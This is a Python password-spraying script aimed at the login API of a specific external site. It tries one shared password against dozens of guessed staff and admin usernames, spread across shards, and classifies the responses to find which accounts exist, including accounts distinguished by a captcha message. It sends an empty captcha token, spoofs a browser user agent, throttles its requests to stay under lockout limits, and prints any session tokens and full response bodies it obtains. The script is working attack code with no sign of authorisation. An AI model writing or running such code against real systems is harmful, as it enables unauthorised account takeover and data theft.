#!/usr/bin/env python3
import json, os, sys, time, urllib.request, urllib.error

BASE = "https://k.hotkey.top"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
SHARD = os.environ.get("SHARD", "0")
BUDGET = int(os.environ.get("BUDGET", "5"))
D = 1.05
TOKEN = ""

JOBS_JSON = r'''{
 "0": [["H"], ["L","staff","1keys123"], ["L","ops","1keys123"], ["L","operator","1keys123"]],
 "1": [["L","manager","1keys123"], ["L","employee","1keys123"], ["L","employee1","1keys123"], ["L","admin1","1keys123"], ["L","admin2","1keys123"]],
 "2": [["L","superadmin","1keys123"], ["L","super_admin","1keys123"], ["L","root","1keys123"], ["L","administrator","1keys123"], ["L","support","1keys123"]],
 "3": [["L","warehouse","1keys123"], ["L","agent","1keys123"], ["L","merchant","1keys123"], ["L","partner","1keys123"], ["L","distributor","1keys123"]],
 "4": [["L","purchaser1","1keys123"], ["L","settlement1","1keys123"], ["L","supplier1","1keys123"], ["L","keyhub","1keys123"], ["L","hotkey","1keys123"]],
 "5": [["L","bgg","1keys123"], ["L","bggadmin","1keys123"], ["L","caigou","1keys123"], ["L","xiaoshou","1keys123"], ["L","jiesuan","1keys123"]],
 "6": [["L","yunying","1keys123"], ["L","zhangsan","1keys123"], ["L","lisi","1keys123"], ["L","wangwu","1keys123"], ["L","test1","1keys123"]],
 "7": [["L","demo1","1keys123"], ["L","sales","1keys123"], ["L","salesperson1","1keys123"], ["L","buyer1","1keys123"], ["L","finance1","1keys123"]],
 "8": [["L","member1","1keys123"], ["L","sales2","1keys123"], ["L","purchaser2","1keys123"], ["L","settlement2","1keys123"], ["L","supplier2","1keys123"]],
 "9": [["L","ops1","1keys123"], ["L","support1","1keys123"], ["L","staff1","1keys123"], ["L","sales01","1keys123"], ["L","sales02","1keys123"]]
}'''
JOBS = json.loads(JOBS_JSON)

def cls(st, b):
    if st == 200:
        return "LOGIN_OK"
    if "真人验证" in b:
        return "EXIST_EMPLOYEE_TURNSTILE"
    if "账号或密码错误" in b:
        return "MISS_OR_SUPPLIER"
    if st == 429:
        return "LOCKED"
    return "OTHER"

def raw(method, path, body=None, token=None, timeout=12):
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*", "Origin": BASE, "Referer": BASE + "/"}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    if token: h["Authorization"] = "Bearer " + token
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        try: b = e.read().decode("utf-8", "replace")
        except Exception: b = ""
        return e.code, b, time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0

def main():
    print("SHARD", SHARD, "START", time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()), flush=True)
    jobs = JOBS.get(SHARD, [])
    tok = TOKEN
    used = 0
    consec_timeout = 0
    for j in jobs:
        if used >= BUDGET: break
        if j[0] == "H":
            st, b, dt = raw("GET", "/api/health")
            print("[H] GET /api/health -> %s %s dt=%.1f" % (st, b[:150], dt), flush=True)
        elif j[0] == "L":
            st, b, dt = raw("POST", "/api/auth/login", body={"username": j[1], "password": j[2], "turnstile_token": ""})
            c = cls(st, b)
            print("[L] %s / %s -> %s %s | %s | dt=%.1f" % (j[1], j[2], st, b[:300].replace("\n", " "), c, dt), flush=True)
            if st == 200:
                try:
                    o = json.loads(b)
                    tok = o.get("token") or o.get("access_token") or tok
                    print("[L] LOGIN_OK user=%s token=%s user_type=%s role=%s user_id=%s" % (j[1], tok, o.get("user_type"), o.get("role"), o.get("user_id")), flush=True)
                    print("[L] FULLBODY %s" % b[:3000], flush=True)
                except Exception as e:
                    print("[L] PARSE_ERR", repr(e), flush=True)
        elif j[0] == "G":
            if not tok:
                print("[G] %s -> no token" % j[1], flush=True)
            else:
                st, b, dt = raw("GET", j[1], token=tok)
                print("[G] %s -> %s %s dt=%.1f" % (j[1], st, b[:2500].replace("\n", " "), dt), flush=True)
        used += 1
        if st == -1:
            consec_timeout += 1
            if consec_timeout >= 2:
                print("[!] 2 consecutive timeouts -> abort", flush=True)
                break
        else:
            consec_timeout = 0
        if used < BUDGET:
            time.sleep(D)
    print("SHARD", SHARD, "DONE", time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()), "used=%d" % used, flush=True)

if __name__ == "__main__":
    main()
